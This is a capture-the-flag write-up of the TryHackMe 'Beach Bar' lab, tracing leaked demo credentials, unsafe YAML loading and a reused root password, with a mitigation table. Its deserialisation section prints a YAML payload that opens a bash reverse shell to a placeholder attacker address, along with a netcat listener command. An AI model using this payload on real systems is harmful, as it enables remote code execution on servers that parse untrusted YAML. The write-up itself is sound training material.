---
title: Beach Bar — TryHackMe Write-up
published: 2026-08-01
description: A TryHackMe lab exploring unsafe YAML deserialisation, exposed test credentials and the consequences of credential reuse.
slug: beach-bar-writeup/beach-bar-writeup
tags: [TryHackMe, CTF, Web Security, Linux, Privilege Escalation]
category: Write-ups
aliases: [/posts/beach-bar-writeup/, /blog/beach-bar-writeup/]
draft: false
---

This was one of the rooms I completed in TryHackMe's Hacker Holidays series. The [Beach Bar room](https://tryhackme.com/room/hh-beachbar-d849f7f7) combines a vulnerable jukebox web application with a Linux privilege escalation challenge.

What I found interesting was that none of its weaknesses existed in isolation. A few small security mistakes chained together to give a much bigger impact.

> **Disclosure:** The original write-up was drafted with AI assistance (Claude), using my actual terminal history and screenshots. The practical work, commands and screenshots were mine. This revision was also edited with AI assistance for clarity. This article contains spoilers for an intentionally vulnerable training lab; flags remain masked.

## Initial reconnaissance

I began with a basic Nikto scan of the authorised challenge target.

```bash
nikto -h http://<target-ip>
```

The application was a Flask app served by Gunicorn, redirecting visitors from the root path to the login page. The scan didn't reveal much beyond a missing `X-Frame-Options` header, so I started looking more closely at the application itself.

## Exposed demonstration credentials

Viewing the login page's HTML source revealed an old test comment containing the demo username and password. Both were `dj`.

Those credentials gave me access to the jukebox dashboard, including its playlist import and export functionality.

This was a good reminder that information hidden in a page's source isn't actually hidden from the person receiving it.

## Unsafe YAML deserialisation

The playlist import accepted YAML input. When the application returned the parsed object representation, I suspected the backend was doing more than simply reading a playlist.

Later, after gaining access to the challenge system, I was able to confirm the problem in the application source:

```python
parsed = yaml.load(content, Loader=yaml.Loader)
```

The application used an unsafe loader on user-controlled YAML. In this lab, that made it possible to construct arbitrary Python objects.

The original challenge payload and listener were:

```yaml
playlist:
  name: !!python/object/apply:os.system
    args: ["bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/9001 0>&1'"]
```

```bash
nc -lvnp 9001
```

Submitting the playlist in the controlled room resulted in a shell as the `bartender` user, allowing me to retrieve the first masked flag.

```text
THM{y************************h}
```

## Privilege escalation

After gaining local access, I inspected the challenge's running processes. A root-owned jukebox daemon had a stream password supplied as a command-line argument.

That meant another local user could see the secret in process listings. More importantly, the same password had been reused for the root account. In the lab, this allowed me to authenticate as root and retrieve the final flag.

```text
THM{c****************************r}
```

The original challenge demonstrated the impact of two separate problems: exposing secrets in process arguments and reusing a service password for a privileged account.

## Root cause analysis

| Finding | Security impact | Mitigation |
| --- | --- | --- |
| Test credentials in HTML | Unintended authenticated access | Remove test credentials and rotate exposed secrets |
| Unsafe YAML loader | Arbitrary code execution | Use a safe loader and validate untrusted data |
| Password in process arguments | Local disclosure of sensitive information | Use a properly protected secret store or file |
| Reused root password | Privilege escalation | Separate service and privileged-account credentials |

## What I learned

The interesting part of Beach Bar wasn't just getting the flags. It was seeing how a seemingly harmless HTML comment could become the first link in a chain that ended with full access to the lab machine.

The room reinforced some basic principles: don't trust input, remove development secrets from production, protect credentials from process inspection and never reuse privileged passwords.

These are small decisions when building an application, but they can have a serious effect on the overall security of a system.
